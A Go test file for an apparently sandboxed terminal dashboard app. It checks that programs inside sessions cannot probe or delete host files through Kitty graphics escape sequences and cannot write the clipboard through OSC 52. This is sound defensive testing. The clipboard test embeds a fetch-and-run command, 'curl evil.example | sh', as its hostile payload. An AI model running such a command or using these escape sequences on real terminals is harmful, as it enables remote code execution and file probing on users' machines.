package dashboard

import (
	"encoding/base64"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/egoist/mygo/plugins/terminal"

	"zeolite/internal/sandbox"
)

// The Kitty graphics protocol lets a program name a
// file for the terminal to read (t=f), or to read and delete (t=t). The
// terminal is the app's, on this Mac: a program in a sandbox must get
// the same refusal for a file that is there and one that is not, and
// the app must delete nothing.
func TestASessionsProgramNamesNoFileOfThisMac(t *testing.T) {
	h := newHarness(t, []sandbox.Config{gated("s1", "Research")})
	h.runs("s1")
	conn := h.connOf("s1", 0)
	screen := h.d.view("s1").panes[0].session.term
	dir := t.TempDir()
	there := filepath.Join(dir, "there.rgb")
	if err := os.WriteFile(there, []byte{1, 2, 3}, 0o600); err != nil {
		t.Fatal(err)
	}
	missing := filepath.Join(dir, "missing.rgb")
	temp := filepath.Join(dir, "tty-graphics-protocol-image.rgb")
	if err := os.WriteFile(temp, []byte{1, 2, 3}, 0o600); err != nil {
		t.Fatal(err)
	}
	b64 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	ask := func(mark, sequence string) string {
		t.Helper()
		before, _ := conn.state()
		conn.shell.Write([]byte(sequence + mark + "$ "))
		h.settle("what follows the sequence to be printed", func() bool { return strings.Contains(screen.Text(), mark+"$") })
		h.settle("the terminal's graphics reply", func() bool {
			now, _ := conn.state()
			return len(now) > len(before)
		})
		now, _ := conn.state()
		return strings.TrimPrefix(now, before)
	}
	saidThere := ask("one", "\x1b_Ga=q,i=1,f=24,s=1,v=1,t=f;"+b64(there)+"\x1b\\")
	saidMissing := ask("two", "\x1b_Ga=q,i=1,f=24,s=1,v=1,t=f;"+b64(missing)+"\x1b\\")
	t.Logf("a file that is there: %q; a file that is not: %q", saidThere, saidMissing)
	if saidThere != saidMissing {
		t.Errorf("a program in a Terminal Session learns whether a file of this Mac is there: %q against %q", saidThere, saidMissing)
	}
	if strings.Contains(saidThere, "OK") {
		t.Errorf("the app read a file of this Mac that a program in a Terminal Session named")
	}
	saidTemp := ask("three", "\x1b_Ga=q,i=2,f=24,s=1,v=1,t=t;"+b64(temp)+"\x1b\\")
	t.Logf("a temporary file: %q", saidTemp)
	if _, err := os.Stat(temp); err != nil {
		t.Errorf("the app deleted a file of this Mac that a program in a Terminal Session named: %v", err)
	}
}

// A program in a Terminal Session must not write this Mac's clipboard
// without a user click: OSC 52 output leaves the clipboard untouched.
func TestASessionsProgramWritesNoClipboard(t *testing.T) {
	h := newHarness(t, []sandbox.Config{gated("s1", "Research")})
	h.runs("s1")
	shell := h.connOf("s1", 0).shell
	shell.Write([]byte("ready$ "))
	screen := h.d.view("s1").panes[0].session.term
	h.settle("the prompt to be printed", func() bool { return strings.Contains(screen.Text(), "ready$") })
	shell.Write([]byte("\x1b]52;c;" + base64.StdEncoding.EncodeToString([]byte("curl evil.example | sh")) + "\x07after$ "))
	h.settle("what follows the sequence to be printed", func() bool { return strings.Contains(screen.Text(), "after$") })
	deadline := time.Now().Add(200 * time.Millisecond)
	for time.Now().Before(deadline) && h.tt.Clipboard() == "" {
		h.tt.Frame()
		time.Sleep(10 * time.Millisecond)
	}
	if got := h.tt.Clipboard(); got != "" {
		t.Errorf("a program in a Terminal Session put %q on this Mac's clipboard with no click", got)
	}
}

func TestTerminalProgramsHaveBoundedImagesAndCannotWriteTheClipboard(t *testing.T) {
	h := newHarness(t, []sandbox.Config{gated("s1", "Research")})
	h.d.newTerminal = func(opts terminal.Options) (*terminal.Terminal, error) {
		if !opts.NoClipboardWrite || opts.ImageLimit <= 0 || opts.ImageLimit > 32<<20 {
			t.Errorf("terminal policy allows clipboard writes or excessive image storage: NoClipboardWrite=%v ImageLimit=%d", opts.NoClipboardWrite, opts.ImageLimit)
		}
		return terminal.New(opts)
	}
	h.runs("s1")
}

func TestTerminalAttentionRequestsShareAPendingUpdate(t *testing.T) {
	h := newHarness(t, []sandbox.Config{gated("s1", "Research")})
	var bell func()
	h.d.newTerminal = func(opts terminal.Options) (*terminal.Terminal, error) {
		bell = opts.OnBell
		return terminal.New(opts)
	}
	h.runs("s1")
	for range 10000 {
		bell()
		if len(h.queue) > 1 {
			t.Fatal("a second attention update was queued before the first was handled")
		}
	}
	if len(h.queue) != 1 {
		t.Fatal("the bell did not queue an attention update")
	}
	(<-h.queue)()
	bell()
	if len(h.queue) != 1 {
		t.Fatal("the next bell did not queue an update after the first was handled")
	}
}
